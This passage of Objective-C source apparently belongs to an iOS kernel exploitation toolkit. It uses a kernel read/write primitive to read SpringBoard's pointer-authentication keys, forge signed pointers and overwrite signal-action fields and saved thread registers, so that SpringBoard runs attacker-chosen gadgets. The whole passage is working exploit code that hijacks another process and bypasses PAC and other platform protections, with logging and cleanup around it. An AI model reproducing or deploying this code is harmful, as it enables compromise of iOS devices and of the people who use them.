    BOOL parkDeliveryMayHaveOccurred = NO;
    BOOL targetParked = NO, released = NO, passed = NO;
    uint64_t selfProc = 0, selfTask = 0;
    uint64_t targetProc = 0, targetTask = 0, firstThread = 0;
    RCDuoProcBSDInfo initialIdentity = {0};
    const RCDuoProcBSDInfo *expectedIdentity = NULL;
    uint64_t parkedThread = 0, parkedState = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t targetPause = 0, targetGetpid = 0, targetTrampoline = 0;
    uint64_t targetStore = 0, targetRepark = 0;
    uint64_t signedPause = 0, signedGetpid = 0, signedStore = 0;
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    uint64_t outerX4 = 0, outerX5 = 0, outerX8 = 0;
    uint64_t outerX19 = 0, outerX20 = 0, outerX21 = 0;
    uint64_t nestedX4 = 0, nestedX5 = 0, nestedX8 = 0;
    uint64_t nestedX19 = 0, nestedX20 = 0, nestedX21 = 0;
    unsigned writtenFields = 0, parkedCount = 0;
    RCDuoSavedStateHead parkedHead = {0};
    RCDuoSavedStateTail parkedTail = {0};
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(210,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"signal-frame bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"signal-frame target name") ||
        strcmp(targetName, "SpringBoard") != 0 ||
        !RCReadPointer(targetTask + o->task_threads, &firstThread,
                       &operationError, @"signal-frame first thread") ||
        !RCRead64(firstThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"signal-frame target ROP key") ||
        !RCRead64(firstThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"signal-frame target JOP key") ||
        (targetRopKey | targetJopKey) == 0) {
        if (!operationError) operationError = RCError(211,
            @"signal-frame target validation failed");
        goto cleanup;
    }
    int identityError = 0;
    if (RCReadProcessIdentity(targetPID, &initialIdentity,
                              &identityError)) {
        if (!RCProcessIdentityIsLiveSpringBoard(&initialIdentity, NULL)) {
            operationError = RCError(211,
                @"signal-frame target process identity did not match SpringBoard");
            goto cleanup;
        }
        expectedIdentity = &initialIdentity;
    } else if (!RCVerifyLiveSpringBoardIdentity(
                   targetPID, NULL, &operationError,
                   @"signal-frame initial")) {
        goto cleanup;
    }

    struct sigaction localAction = {0};
    localAction.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&localAction.sa_mask);
    if (sigaction(gateSignal, &localAction, &oldLocalAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"local SIGALRM probe failed: %s", strerror(errno)]);
        goto cleanup;
    }
    localActionInstalled = YES;
    uint64_t localTrampolineRaw = 0;
    if (!RCRead64(selfProc + o->proc_sigacts +
                      RCSignalTrampolineOffset +
                      gateSignal * sizeof(uint64_t),
                  &localTrampolineRaw, &operationError,
                  @"signal-frame local trampoline")) goto cleanup;
    if (sigaction(gateSignal, &oldLocalAction, NULL) != 0) {
        operationError = RCError(errno,
            @"local SIGALRM probe restore failed");
        goto cleanup;
    }
    localActionInstalled = NO;

    void *pauseSymbol = dlsym(RTLD_DEFAULT, "pause");
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    uint64_t localPause = (uint64_t)(uintptr_t)pauseSymbol & kDuoUserVAMask;
    uint64_t localGetpid = (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    uint64_t localTrampoline = localTrampolineRaw & kDuoUserVAMask;
    intptr_t pauseSlide = 0, getpidSlide = 0, trampolineSlide = 0;
    uint32_t targetSlide = 0;
    if (!localPause || !localGetpid || !localTrampoline ||
        !RCDyldSlideForAddress(pauseSymbol, &pauseSlide) ||
        !RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        !RCDyldSlideForAddress(
            (const void *)(uintptr_t)localTrampoline, &trampolineSlide) ||
        pauseSlide < 0 || pauseSlide != getpidSlide ||
        pauseSlide != trampolineSlide ||
        (uint64_t)pauseSlide > UINT32_MAX ||
        !RCRead32(targetTask + o->task_shared_region_slide, &targetSlide,
                  &operationError, @"signal-frame target cache slide")) {
        if (!operationError) operationError = RCError(212,
            @"signal-frame shared-cache translation failed");
        goto cleanup;
    }
    targetPause = localPause - (uint64_t)pauseSlide + targetSlide;
    targetGetpid = localGetpid - (uint64_t)getpidSlide + targetSlide;
    targetTrampoline = localTrampoline - (uint64_t)trampolineSlide +
        targetSlide;
    targetStore = unslidStoreX10ToX9 + targetSlide;
    targetRepark = unslidReparkPause + targetSlide;
    uint64_t targetAuthenticatedCall = targetTrampoline +
        RCSigtrampAuthenticatedCallOffset;
    if (!targetPause || targetPause > kDuoUserVAMask ||
        !targetGetpid || targetGetpid > kDuoUserVAMask ||
        !targetTrampoline || targetTrampoline > kDuoUserVAMask ||
        !targetStore || targetStore > kDuoUserVAMask ||
        !targetRepark || targetRepark > kDuoUserVAMask ||
        targetAuthenticatedCall > kDuoUserVAMask) {
        operationError = RCError(212,
            @"translated signal-frame addresses were invalid");
        goto cleanup;
    }
    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &signer, &operationError) ||
        !RCExecutePACSigner(&signer,
                            targetPause, 0, targetGetpid, 0,
                            &signedPause, &signedGetpid,
                            &operationError)) goto cleanup;
    RCDestroyPACSigner(&signer);
    if (storeRepark) {
        uint64_t signedUnused = 0;
        if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                                &storeSigner, &operationError) ||
            !RCExecutePACSigner(&storeSigner,
                                targetStore, 0, targetGetpid, 0,
                                &signedStore, &signedUnused,
                                &operationError)) goto cleanup;
        RCDestroyPACSigner(&storeSigner);
    }

    uint64_t targetSigacts = targetProc + o->proc_sigacts;
    fieldAddress[0] = targetSigacts + gateSignal * sizeof(uint64_t);
    fieldAddress[1] = targetSigacts + releaseSignal * sizeof(uint64_t);
    fieldAddress[2] = targetSigacts + parkSignal * sizeof(uint64_t);
    fieldAddress[3] = targetSigacts + RCSignalTrampolineOffset +
        gateSignal * sizeof(uint64_t);
    fieldAddress[4] = targetSigacts + RCSignalTrampolineOffset +
        releaseSignal * sizeof(uint64_t);
    fieldAddress[5] = targetSigacts + RCSignalTrampolineOffset +
        parkSignal * sizeof(uint64_t);
    fieldAddress[6] = targetSigacts + RCSignalCatchMaskOffset +
        (gateSignal & ~1) * sizeof(uint32_t);
    fieldAddress[7] = targetSigacts + RCSignalCatchMaskOffset +
        (releaseSignal & ~1) * sizeof(uint32_t);
    fieldAddress[8] = targetProc + (o->proc_sigmask & ~7U);
    fieldAddress[9] = targetProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"signal-frame field %u", index])) goto cleanup;
    }
    if (originalField[0] || originalField[1] || originalField[2] ||
        originalField[3] || originalField[4] || originalField[5] ||
        (originalField[8] & ((uint64_t)signalBits << 32)) != 0 ||
        ((uint32_t)originalField[9] & signalBits) != 0) {
        operationError = RCError(213,
            @"SpringBoard signal-frame slots were already occupied");
        goto cleanup;
    }
    armedField[0] = signedPause;
    /* Keep a valid returning action until the exact destination is known. */
    armedField[1] = signedGetpid;
    armedField[2] = signedPause;
    armedField[3] = targetTrampoline;
    armedField[4] = targetTrampoline;
    armedField[5] = targetTrampoline;
    armedField[6] = originalField[6] &
        (gateSignal & 1 ? UINT64_C(0x00000000ffffffff) :
                          UINT64_C(0xffffffff00000000));
    /* SIGUSR1/SIGUSR2 share this aligned pair; clear both action masks. */
    armedField[7] = 0;
    armedField[8] = originalField[8] &
        ~((uint64_t)signalBits << 32);
    armedField[9] = originalField[9] | signalBits;
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"signal-frame arm field %u",
                                       index])) goto cleanup;
        writtenFields = index + 1;
    }
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"signal-frame-arm")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME PARK_READY pid=%d host_signal=%d window_s=%d pause=0x%016llx trampoline=0x%016llx",
        targetPID, parkSignal, RCHostWindowSeconds, targetPause,
        targetTrampoline);
    parkDeliveryMayHaveOccurred = YES;
    BOOL outerObserved = NO;
    CFAbsoluteTime parkDeadline = CFAbsoluteTimeGetCurrent() +
        RCHostWindowSeconds;
    while (CFAbsoluteTimeGetCurrent() < parkDeadline) {
        if (!RCVerifyLiveSpringBoardIdentity(
                targetPID, expectedIdentity, &operationError,
                @"signal-frame park poll")) {
            writtenFields = 0;
            targetParked = NO;
            goto cleanup;
        }
        uint64_t pollState = 0;
        RCDuoSavedStateHead pollHead = {0};
        RCDuoSavedStateTail pollTail = {0};
        if (RCReadSavedStateSparse(firstThread, &pollState,
                                   &pollHead, &pollTail, NULL,
                                   @"signal-frame park poll")) {
            uint64_t pollPC = pollTail.pc & kDuoUserVAMask;
            uint64_t pollLR = pollTail.lr & kDuoUserVAMask;
            if ((pollPC >= targetPause &&
                 pollPC < targetPause + 0x200) ||
                (pollLR >= targetPause &&
                 pollLR < targetPause + 0x200)) {
                outerObserved = YES;
                break;
            }
        }
        usleep(50000);
    }
    if (!outerObserved) {
        operationError = RCError(215,
            @"host park signal was not observed before the deadline");
        goto cleanup;
    }

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"signal-frame park")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t listHead = targetTask + o->task_threads;
    uint64_t currentThread = 0;
    if (!RCReadPointer(listHead, &currentThread, &operationError,
                       @"signal-frame first parked thread")) goto cleanup;
    for (unsigned traversed = 0; traversed < 64; ++traversed) {
        uint64_t stateAddress = 0, nextThread = 0;
        RCDuoSavedStateHead stateHead = {0};
        RCDuoSavedStateTail stateTail = {0};
        if (RCReadSavedStateSparse(currentThread, &stateAddress,
                                   &stateHead, &stateTail, NULL,
                                   @"signal-frame park candidate")) {
            uint64_t pc = stateTail.pc & kDuoUserVAMask;
            uint64_t lr = stateTail.lr & kDuoUserVAMask;
            if ((pc >= targetPause && pc < targetPause + 0x200) ||
                (lr >= targetPause && lr < targetPause + 0x200)) {
                ++parkedCount;
                parkedThread = currentThread;
                parkedState = stateAddress;
                parkedHead = stateHead;
                parkedTail = stateTail;
            }
        }
        if (!RCReadPointer(currentThread + o->thread_task_threads,
                           &nextThread, NULL,
                           @"signal-frame next parked thread") ||
            nextThread == listHead || nextThread == currentThread) break;
        currentThread = nextThread;
    }
    if (parkedCount != 1) {
        operationError = RCError(215, [NSString stringWithFormat:
            @"expected one parked signal thread, found %u", parkedCount]);
        goto cleanup;
    }
    targetParked = YES;
    uint64_t parkedRopKey = 0, parkedJopKey = 0;
    if (!RCRead64(parkedThread + o->thread_rop_pid, &parkedRopKey,
                  &operationError, @"signal-frame parked ROP key") ||
        !RCRead64(parkedThread + o->thread_jop_pid, &parkedJopKey,
                  &operationError, @"signal-frame parked JOP key") ||
        parkedRopKey != targetRopKey || parkedJopKey != targetJopKey ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[4]),
                  &outerX4, &operationError, @"signal-frame outer x4") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[5]),
                  &outerX5, &operationError, @"signal-frame outer x5") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[8]),
                  &outerX8, &operationError, @"signal-frame outer x8") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[19]),
                  &outerX19, &operationError, @"signal-frame outer x19") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[20]),
                  &outerX20, &operationError, @"signal-frame outer x20") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[21]),
                  &outerX21, &operationError, @"signal-frame outer x21")) {
        if (!operationError) operationError = RCError(216,
            @"outer signal frame validation failed");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME OUTER thread=0x%016llx state=0x%016llx sp=0x%016llx ucontext=0x%016llx token=0x%016llx x19=0x%016llx x20=0x%016llx x21=0x%016llx",
        parkedThread, parkedState, parkedTail.sp, outerX4, outerX5,
        outerX19, outerX20, outerX21);
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME NEST_READY pid=%d host_signal=%d window_s=%d",
        targetPID, gateSignal, RCHostWindowSeconds);
    BOOL nestedObserved = NO;
    CFAbsoluteTime nestDeadline = CFAbsoluteTimeGetCurrent() +
        RCHostWindowSeconds;
    while (CFAbsoluteTimeGetCurrent() < nestDeadline) {
        if (!RCVerifyLiveSpringBoardIdentity(
                targetPID, expectedIdentity, &operationError,
                @"signal-frame nest poll")) {
            writtenFields = 0;
            targetParked = NO;
            goto cleanup;
        }
        uint64_t pollState = 0, pollX20 = 0;
        RCDuoSavedStateHead pollHead = {0};
        RCDuoSavedStateTail pollTail = {0};
        if (RCReadSavedStateSparse(parkedThread, &pollState,
                                   &pollHead, &pollTail, NULL,
                                   @"signal-frame nest poll") &&
            RCRead64(pollState + offsetof(RCDuoSavedState64, x[20]),
                     &pollX20, NULL, @"signal-frame nest poll x20")) {
            uint64_t pollPC = pollTail.pc & kDuoUserVAMask;
            uint64_t pollLR = pollTail.lr & kDuoUserVAMask;
            BOOL pollPaused =
                (pollPC >= targetPause && pollPC < targetPause + 0x200) ||
                (pollLR >= targetPause && pollLR < targetPause + 0x200);
            if (pollPaused && pollX20 != outerX20) {
                nestedObserved = YES;
                break;
            }
        }
        usleep(50000);
    }
    if (!nestedObserved) {
        operationError = RCError(217,
            @"host nested signal was not observed before the deadline");
        goto cleanup;
    }

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"signal-frame nested park")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t nestedState = 0;
    RCDuoSavedStateHead nestedHead = {0};
    RCDuoSavedStateTail nestedTail = {0};
    if (!RCReadSavedStateSparse(parkedThread, &nestedState,
                                &nestedHead, &nestedTail,
                                &operationError,
                                @"signal-frame nested state") ||
        nestedState != parkedState ||
        !((((nestedTail.pc & kDuoUserVAMask) >= targetPause &&
             (nestedTail.pc & kDuoUserVAMask) < targetPause + 0x200) ||
            ((nestedTail.lr & kDuoUserVAMask) >= targetPause &&
             (nestedTail.lr & kDuoUserVAMask) < targetPause + 0x200))) ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[4]),
                  &nestedX4, &operationError, @"signal-frame nested x4") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[5]),
                  &nestedX5, &operationError, @"signal-frame nested x5") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[8]),
                  &nestedX8, &operationError, @"signal-frame nested x8") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[19]),
                  &nestedX19, &operationError, @"signal-frame nested x19") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[20]),
                  &nestedX20, &operationError, @"signal-frame nested x20") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[21]),
                  &nestedX21, &operationError, @"signal-frame nested x21") ||
        !nestedX19 || !nestedX20 || !nestedX21 ||
        nestedX20 == outerX20) {
        if (!operationError) operationError = RCError(217,
            @"nested signal frame validation failed");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME NESTED sp=0x%016llx ucontext=0x%016llx token=0x%016llx x19=0x%016llx x20=0x%016llx x21=0x%016llx",
        nestedTail.sp, nestedX4, nestedX5,
        nestedX19, nestedX20, nestedX21);

    uint64_t nestedContextPC = 0;
    if (storeRepark) {
        nestedContextPC = nestedX20 + RCSignalContextPCOffset;
        if (nestedContextPC < nestedX20 ||
            nestedContextPC < nestedTail.sp ||
            nestedContextPC + sizeof(uint64_t) > outerX20) {
            operationError = RCError(218,
                @"nested signal context PC slot was outside the active frame");
            goto cleanup;
        }
    }
    if ((storeRepark && !RCWriteSavedStateWord(
            nestedState + offsetof(RCDuoSavedState64, x[9]),
            nestedContextPC, &operationError,
            @"signal-frame store destination x9")) ||
        (storeRepark && !RCWriteSavedStateWord(
            nestedState + offsetof(RCDuoSavedState64, x[10]),
            targetRepark, &operationError,
            @"signal-frame store value x10")) ||
        !RCWriteSavedStateWord(
            nestedState + offsetof(RCDuoSavedState64, x[8]),
            storeRepark ? signedStore : signedGetpid, &operationError,
            storeRepark ? @"signal-frame signed store x8" :
                          @"signal-frame signed getpid x8") ||
        !RCWriteSavedStateWord(fieldAddress[4],
                               targetAuthenticatedCall,
                               &operationError,
                               @"signal-frame interior trampoline") ||
        !RCQuiesceTransport(180000, logger, &operationError,
                            @"signal-frame-call")) goto cleanup;
    if (storeRepark) {
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME CALL_READY pid=%d host_signal=%d window_s=%d function=store64 target=0x%016llx entry=0x%016llx value=0x%016llx destination=0x%016llx continuation_context=0x%016llx continuation_token=0x%016llx",
            targetPID, releaseSignal, RCHostWindowSeconds,
            targetStore, targetAuthenticatedCall, targetRepark,
            nestedContextPC, nestedX20, nestedX19);
    } else {
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME CALL_READY pid=%d host_signal=%d window_s=%d function=getpid target=0x%016llx entry=0x%016llx continuation_context=0x%016llx continuation_token=0x%016llx",
            targetPID, releaseSignal, RCHostWindowSeconds,
            targetGetpid, targetAuthenticatedCall, nestedX20, nestedX19);
    }
    BOOL callObserved = NO;
    if (storeRepark) {
        /* A bad user-space gadget can make launchd replace SpringBoard
         * immediately while the old proc remains observable briefly.  Give
         * that crash/reap path time to finish before touching the saved
         * kernel thread even once. */
        usleep(RCStoreCrashGraceUsec);
        if (!RCVerifyLiveSpringBoardIdentity(
                targetPID, expectedIdentity, &operationError,
                @"signal-frame store grace")) {
            writtenFields = 0;
            targetParked = NO;
            goto cleanup;
        }
        callObserved = YES;
    } else {
        CFAbsoluteTime callDeadline = CFAbsoluteTimeGetCurrent() +
            RCHostWindowSeconds;
        while (CFAbsoluteTimeGetCurrent() < callDeadline) {
            if (!RCVerifyLiveSpringBoardIdentity(
                    targetPID, expectedIdentity, &operationError,
                    @"signal-frame call poll")) {
                /* The action failed in user space.  Its proc/thread
                 * allocations can already carry new MTE tags; never touch
                 * or restore them. */
                writtenFields = 0;
                targetParked = NO;
                goto cleanup;
            }
            uint64_t pollState = 0, pollX20 = 0;
            RCDuoSavedStateHead pollHead = {0};
            RCDuoSavedStateTail pollTail = {0};
            if (RCReadSavedStateSparse(parkedThread, &pollState,
                                       &pollHead, &pollTail, NULL,
                                       @"signal-frame call poll") &&
                RCRead64(pollState + offsetof(RCDuoSavedState64, x[20]),
                         &pollX20, NULL,
                         @"signal-frame call poll x20")) {
                uint64_t pollPC = pollTail.pc & kDuoUserVAMask;
                uint64_t pollLR = pollTail.lr & kDuoUserVAMask;
                BOOL pollPaused =
                    (pollPC >= targetPause &&
                     pollPC < targetPause + 0x200) ||
                    (pollLR >= targetPause &&
                     pollLR < targetPause + 0x200);
                if (!pollPaused || pollX20 != nestedX20) {
                    callObserved = YES;
                    break;
                }
            }
            usleep(50000);
        }
    }
    if (!callObserved) {
        operationError = RCError(219,
            @"host call signal was not observed before the deadline");
        goto cleanup;
    }

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"signal-frame call")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t returnedState = 0;
    RCDuoSavedStateHead returnedHead = {0};
    RCDuoSavedStateTail returnedTail = {0};
    uint64_t returnedX8 = 0, returnedX19 = 0;
    uint64_t returnedX20 = 0, returnedX21 = 0;
    if (!RCReadSavedStateSparse(parkedThread, &returnedState,
                                &returnedHead, &returnedTail,
                                &operationError,
                                @"signal-frame returned state") ||
        returnedState != parkedState ||
        !RCRead64(returnedState + offsetof(RCDuoSavedState64, x[8]),
                  &returnedX8, &operationError,
                  @"signal-frame returned x8") ||
        !RCRead64(returnedState + offsetof(RCDuoSavedState64, x[19]),
                  &returnedX19, &operationError,
                  @"signal-frame returned x19") ||
        !RCRead64(returnedState + offsetof(RCDuoSavedState64, x[20]),
                  &returnedX20, &operationError,
                  @"signal-frame returned x20") ||
        !RCRead64(returnedState + offsetof(RCDuoSavedState64, x[21]),
                  &returnedX21, &operationError,
                  @"signal-frame returned x21")) {
        if (!operationError) operationError = RCError(219,
            @"getpid signal frame could not be sampled after return");
        goto cleanup;
    }
    uint64_t returnedPC = returnedTail.pc & kDuoUserVAMask;
    uint64_t returnedLR = returnedTail.lr & kDuoUserVAMask;
    BOOL returnedReparked =
        (returnedPC >= targetRepark &&
         returnedPC < targetRepark + 0x200) ||
        (returnedLR >= targetRepark &&
         returnedLR < targetRepark + 0x200);
    if (storeRepark) {
        if (!returnedReparked) {
            operationError = RCError(220,
                @"store64 did not resume through the alternate pause frame");
            goto cleanup;
        }
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME STORE_RESULT function=store64 stored=1 reparked=1 pc=0x%016llx lr=0x%016llx destination=0x%016llx value=0x%016llx",
            returnedPC, returnedLR, nestedContextPC, targetRepark);
        if (!RCWriteSavedStateWord(fieldAddress[1], signedGetpid,
                                   &operationError,
                                   @"signal-frame release action") ||
            !RCWriteSavedStateWord(fieldAddress[4], targetTrampoline,
                                   &operationError,
                                   @"signal-frame release trampoline") ||
            !RCQuiesceTransport(180000, logger, &operationError,
                                @"signal-frame-store-release")) {
            goto cleanup;
        }
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME RELEASE_READY pid=%d host_signal=%d window_s=%d",
            targetPID, releaseSignal, RCHostWindowSeconds);
        usleep(RCStoreCrashGraceUsec);
        if (!RCVerifyLiveSpringBoardIdentity(
                targetPID, expectedIdentity, &operationError,
                @"signal-frame store release grace")) {
            writtenFields = 0;
            targetParked = NO;
            goto cleanup;
        }
        uint64_t releaseState = 0;
        RCDuoSavedStateHead releaseHead = {0};
        RCDuoSavedStateTail releaseTail = {0};
        BOOL releaseObserved =
            RCReadSavedStateSparse(parkedThread, &releaseState,
                                   &releaseHead, &releaseTail, NULL,
                                   @"signal-frame store release sample");
        if (releaseObserved) {
            uint64_t releasePC = releaseTail.pc & kDuoUserVAMask;
            uint64_t releaseLR = releaseTail.lr & kDuoUserVAMask;
            releaseObserved =
                !((releasePC >= targetPause &&
                   releasePC < targetPause + 0x200) ||
                  (releaseLR >= targetPause &&
                   releaseLR < targetPause + 0x200) ||
                  (releasePC >= targetRepark &&
                   releasePC < targetRepark + 0x200) ||
                  (releaseLR >= targetRepark &&
                   releaseLR < targetRepark + 0x200));
        }
        if (!releaseObserved) {
            operationError = RCError(221,
                @"store64 signal frame remained parked after release");
            goto cleanup;
        }
        if (!RCVerifySpringBoardKernelIdentity(
                targetPID, info.kernelSlide, targetProc,
                &operationError, @"signal-frame store release")) {
            writtenFields = 0;
            goto cleanup;
        }
        for (int index = RCSignalFieldCount - 1; index >= 0; --index) {
            if (!RCWriteSavedStateWord(fieldAddress[index],
                                       originalField[index],
                                       &operationError,
                                       [NSString stringWithFormat:
                                           @"signal-frame restore field %d",
                                           index])) goto cleanup;
        }
        writtenFields = 0;
        released = YES;
        targetParked = NO;
        passed = YES;
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME PASS function=store64 pid=%d reparked=1 released=1 fields_restored=1 kernel_jop_write=0",
            targetPID);
        goto cleanup;
    }
    BOOL returnedParked =
        (returnedPC >= targetPause && returnedPC < targetPause + 0x200) ||
        (returnedLR >= targetPause && returnedLR < targetPause + 0x200);
    if (!returnedParked) {
        /* SIGUSR1 interrupted the nested pause.  The exact nested frame's
         * continuation can make both pause syscalls return, which is a
         * complete release rather than a failed repark. */
        released = YES;
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME CALL_RESULT function=getpid returned=1 fully_released=1 pc=0x%016llx lr=0x%016llx",
            returnedPC, returnedLR);
        for (int index = RCSignalFieldCount - 1; index >= 0; --index) {
            if (!RCWriteSavedStateWord(fieldAddress[index],
                                       originalField[index],
                                       &operationError,
                                       [NSString stringWithFormat:
                                           @"signal-frame restore field %d",
                                           index])) goto cleanup;
        }
        writtenFields = 0;
        targetParked = NO;
        passed = YES;
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME PASS function=getpid pid=%d released=1 fields_restored=1 kernel_jop_write=0",
            targetPID);
        goto cleanup;
    }
    if (returnedX8 != outerX8 || returnedX19 != outerX19 ||
        returnedX20 != outerX20 || returnedX21 != outerX21) {
        operationError = RCError(219,
            @"getpid signal frame reparked with a mismatched continuation");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME CALL_RESULT function=getpid returned=1 outer_reparked=1 x8_restored=1 continuation_restored=1");

    if (!RCWriteSavedStateWord(fieldAddress[4], targetTrampoline,
                               &operationError,
                               @"signal-frame restore release trampoline") ||
        !RCQuiesceTransport(180000, logger, &operationError,
                            @"signal-frame-release")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME RELEASE_READY pid=%d host_signal=%d window_s=%d",
        targetPID, releaseSignal, RCHostWindowSeconds);
    sleep(RCHostWindowSeconds);

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"signal-frame release")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t releasedState = 0;
    RCDuoSavedStateHead releasedHead = {0};
    RCDuoSavedStateTail releasedTail = {0};
    if (!RCReadSavedStateSparse(parkedThread, &releasedState,
                                &releasedHead, &releasedTail,
                                &operationError,
                                @"signal-frame released thread")) {
        goto cleanup;
    }
    uint64_t releasedPC = releasedTail.pc & kDuoUserVAMask;
    uint64_t releasedLR = releasedTail.lr & kDuoUserVAMask;
    released = !((releasedPC >= targetPause &&
                  releasedPC < targetPause + 0x200) ||
                 (releasedLR >= targetPause &&
                  releasedLR < targetPause + 0x200));
    if (!released) {
        operationError = RCError(221,
            @"signal-frame thread remained parked after release");
        goto cleanup;
    }
    for (int index = RCSignalFieldCount - 1; index >= 0; --index) {
        if (!RCWriteSavedStateWord(fieldAddress[index],
                                   originalField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"signal-frame restore field %d",
                                       index])) goto cleanup;
    }
    writtenFields = 0;
    targetParked = NO;
    passed = YES;
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME PASS function=getpid pid=%d released=1 fields_restored=1 kernel_jop_write=0",
        targetPID);

cleanup:
    if (localActionInstalled)
        (void)sigaction(gateSignal, &oldLocalAction, NULL);
    if (MACH_PORT_VALID(signer.thread) || signer.cooperativeCreated)
        RCDestroyPACSigner(&signer);
    if (MACH_PORT_VALID(storeSigner.thread) ||
        storeSigner.cooperativeCreated)
        RCDestroyPACSigner(&storeSigner);
    if (writtenFields) {
        BOOL liveIdentity = RCVerifyLiveSpringBoardIdentity(
            targetPID, expectedIdentity, NULL,
            @"signal-frame cleanup");
        BOOL sameTarget = liveIdentity && RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc, NULL,
            @"signal-frame cleanup");
        if (!sameTarget) {
            writtenFields = 0;
        } else if ((!parkDeliveryMayHaveOccurred && !targetParked) ||
                   released) {
            BOOL restored = YES;
            for (int index = (int)writtenFields - 1;
                 index >= 0; --index) {
                restored = RCWriteSavedStateWord(
                    fieldAddress[index], originalField[index], NULL,
                    @"signal-frame cleanup field") && restored;
            }
            if (restored) writtenFields = 0;
        } else {
            RCLog(logger,
                @"RC DUO SIGNAL_FRAME RETAINED parked=%d fields=%u restart_required=1",
                targetParked, writtenFields);
        }
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError)
            operationError = RCError(endStatus,
                @"signal-frame bulk cleanup failed");
    }
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME SUMMARY result=%@ elapsed_ms=%.3f parked=%d released=%d fields_pending=%u error=%@",
        passed ? @"PASS" : @"FAIL",
        (CFAbsoluteTimeGetCurrent() - started) * 1000.0,
        targetParked, released, writtenFields,
        operationError.localizedDescription ?: @"none");
    if (!passed && error) *error = operationError ?: RCError(222,
        @"signal-frame getpid proof failed");
    return passed && writtenFields == 0;
}

static BOOL RCPmapAliasExactProbe(krw_log_block_t logger,
                                  NSError **error) {
    NSError *retiredError = RCError(177,
        @"pmap alias path retired: SPTM PAPT mappings are per-pmap, not a global PA + delta");
    RCLog(logger,
        @"RC DUO PMAP_EXACT_SUMMARY result=RETIRED elapsed_ms=0.000 reads=0 writes=0 error=%@",
        retiredError.localizedDescription);
    if (error) *error = retiredError;
    return NO;

#if 0
    /*
     * Exact-layout experiment retained only as static evidence.  Two live
     * pmaps on 24A94425 had different (tte - ttep) values because SPTM maps
     * their page tables through distinct PAPTs.  No child-table or leaf read
     * is safe from this process, so this code must never enter the binary.
     */
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(175,
            @"pmap alias probe requires exact Duo KRW");
        return NO;
